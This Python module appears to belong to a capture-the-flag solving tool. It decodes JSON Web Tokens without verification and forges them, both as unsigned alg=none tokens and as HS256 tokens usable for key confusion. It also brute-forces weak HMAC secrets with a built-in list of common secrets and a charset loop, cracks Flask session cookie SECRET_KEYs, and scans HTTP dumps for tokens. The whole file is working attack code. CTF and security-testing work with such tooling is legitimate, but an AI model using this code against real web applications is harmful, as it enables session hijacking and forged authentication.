"""Web CTF cryptographic attacks: JWT cracking/forging & Flask session cookie cracking."""

import base64
import hashlib
import hmac
import itertools
import json
import re
import string
import zlib

from app.attacks.hash_attacks import _BUILTIN_CANDIDATES
from app.flagfinder.flag_finder import find_flags

_JWT_SECRETS = (
    *_BUILTIN_CANDIDATES,
    "jwt_secret", "supersecret", "mysecret", "secretkey", "secret_key",
    "flask", "flask_secret", "dev", "development", "key", "jwt", "1234",
    "super_secret_key", "s3cr3t", "topsecret", "your-256-bit-secret",
)

_JWT_RE = re.compile(r"eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*")
_FLASK_COOKIE_RE = re.compile(r"(?:\.?eyJ[A-Za-z0-9_-]{4,}\.[A-Za-z0-9_-]{4,12}\.[A-Za-z0-9_-]{20,})")


def _b64url_decode(segment: str) -> bytes:
    padded = segment + ("=" * ((4 - len(segment) % 4) % 4))
    return base64.urlsafe_b64decode(padded)


def _b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def decode_jwt(token: str) -> dict | None:
    """Decode a JWT without verifying signature."""
    parts = token.strip().split(".")
    if len(parts) != 3:
        return None
    try:
        header = json.loads(_b64url_decode(parts[0]).decode("utf-8"))
        payload = json.loads(_b64url_decode(parts[1]).decode("utf-8"))
    except (ValueError, UnicodeDecodeError):
        return None

    if not isinstance(header, dict) or not isinstance(payload, dict):
        return None

    return {
        "header": header,
        "payload": payload,
        "signature": parts[2],
        "signing_input": f"{parts[0]}.{parts[1]}".encode("ascii"),
    }


def forge_jwt_alg_none(payload: dict, alg_variant: str = "none") -> str:
    """Craft an unsigned alg=none JWT token."""
    header_b64 = _b64url_encode(json.dumps({"alg": alg_variant, "typ": "JWT"}, separators=(",", ":")).encode())
    payload_b64 = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    return f"{header_b64}.{payload_b64}."


def forge_jwt_hs256(payload: dict, secret: bytes, header_extra: dict | None = None) -> str:
    """Sign a JWT with HS256 using `secret` (also useful for RS256->HS256 key confusion)."""
    header = {"alg": "HS256", "typ": "JWT"}
    if header_extra:
        header.update(header_extra)
    header_b64 = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    payload_b64 = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    signing_input = f"{header_b64}.{payload_b64}".encode("ascii")
    sig = hmac.new(secret, signing_input, hashlib.sha256).digest()
    return f"{header_b64}.{payload_b64}.{_b64url_encode(sig)}"


def analyze_jwt(
    token: str,
    wordlist: list[str] | None = None,
    brute_max_len: int = 0,
    charset: str = "lower",
    flag_format: str | None = None,
) -> dict:
    """Decode a JWT, extract embedded flags, and crack weak HMAC secrets."""
    decoded = decode_jwt(token)
    if not decoded:
        return {"valid": False, "error": "Invalid JWT structure."}

    alg = str(decoded["header"].get("alg", "")).upper()
    flags = find_flags(json.dumps(decoded["header"]) + " " + json.dumps(decoded["payload"]), flag_format=flag_format)

    result: dict = {
        "valid": True,
        "alg": alg,
        "header": decoded["header"],
        "payload": decoded["payload"],
        "flags": flags,
        "alg_none_token": forge_jwt_alg_none(decoded["payload"]),
        "cracked": False,
    }

    hash_fn = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}.get(alg)
    if not hash_fn or not decoded["signature"]:
        return result

    try:
        target_sig = _b64url_decode(decoded["signature"])
    except ValueError:
        return result

    signing_input = decoded["signing_input"]
    candidates = list(_JWT_SECRETS) + (list(wordlist) if wordlist else [])
    for secret in candidates:
        s_clean = secret.strip()
        if not s_clean:
            continue
        if hmac.compare_digest(hmac.new(s_clean.encode("utf-8"), signing_input, hash_fn).digest(), target_sig):
            result["cracked"] = True
            result["secret"] = s_clean
            return result

    if brute_max_len > 0:
        chars = {"digits": string.digits, "lower": string.ascii_lowercase, "alnum": string.ascii_lowercase + string.digits}.get(
            charset, charset
        )
        for length in range(1, brute_max_len + 1):
            for combo in itertools.product(chars, repeat=length):
                secret = "".join(combo)
                if hmac.compare_digest(hmac.new(secret.encode("utf-8"), signing_input, hash_fn).digest(), target_sig):
                    result["cracked"] = True
                    result["secret"] = secret
                    return result

    return result


def decode_flask_cookie(cookie: str) -> dict | None:
    """Decode a Flask/itsdangerous signed session cookie payload."""
    cleaned = cookie.strip().strip('"').strip("'")
    compressed = cleaned.startswith(".")
    body = cleaned[1:] if compressed else cleaned
    parts = body.split(".")
    if len(parts) != 3:
        return None

    payload_b64, timestamp_b64, sig_b64 = parts
    try:
        raw_payload = _b64url_decode(payload_b64)
        if compressed:
            raw_payload = zlib.decompress(raw_payload)
        payload = json.loads(raw_payload.decode("utf-8"))
    except (ValueError, zlib.error, UnicodeDecodeError):
        return None

    return {
        "compressed": compressed,
        "payload": payload,
        "timestamp": timestamp_b64,
        "signature": sig_b64,
        "signing_input": f"{'.' if compressed else ''}{payload_b64}.{timestamp_b64}".encode("ascii"),
    }


def crack_flask_cookie(
    cookie: str,
    wordlist: list[str] | None = None,
    flag_format: str | None = None,
) -> dict:
    """Decode a Flask session cookie and attempt to crack its SECRET_KEY."""
    decoded = decode_flask_cookie(cookie)
    if not decoded:
        return {"valid": False, "error": "Invalid Flask session cookie."}

    flags = find_flags(json.dumps(decoded["payload"]), flag_format=flag_format)
    result: dict = {
        "valid": True,
        "payload": decoded["payload"],
        "flags": flags,
        "cracked": False,
    }

    try:
        target_sig = _b64url_decode(decoded["signature"])
    except ValueError:
        return result

    signing_input = decoded["signing_input"]
    candidates = list(_JWT_SECRETS) + (list(wordlist) if wordlist else [])
    for secret in candidates:
        s_clean = secret.strip()
        if not s_clean:
            continue
        derived_key = hmac.new(s_clean.encode("utf-8"), b"cookie-session", hashlib.sha1).digest()
        sig = hmac.new(derived_key, signing_input, hashlib.sha1).digest()
        if hmac.compare_digest(sig, target_sig):
            result["cracked"] = True
            result["secret"] = s_clean
            return result

    return result


def find_tokens_in_text(text: str) -> dict[str, list[str]]:
    """Find JWTs and Flask session cookies embedded inside arbitrary text/HTTP dumps."""
    jwts = list(dict.fromkeys(_JWT_RE.findall(text)))
    flask_cookies = [
        tok for tok in dict.fromkeys(_FLASK_COOKIE_RE.findall(text))
        if tok not in jwts and decode_flask_cookie(tok) is not None
    ]
    return {"jwts": jwts, "flask_cookies": flask_cookies}
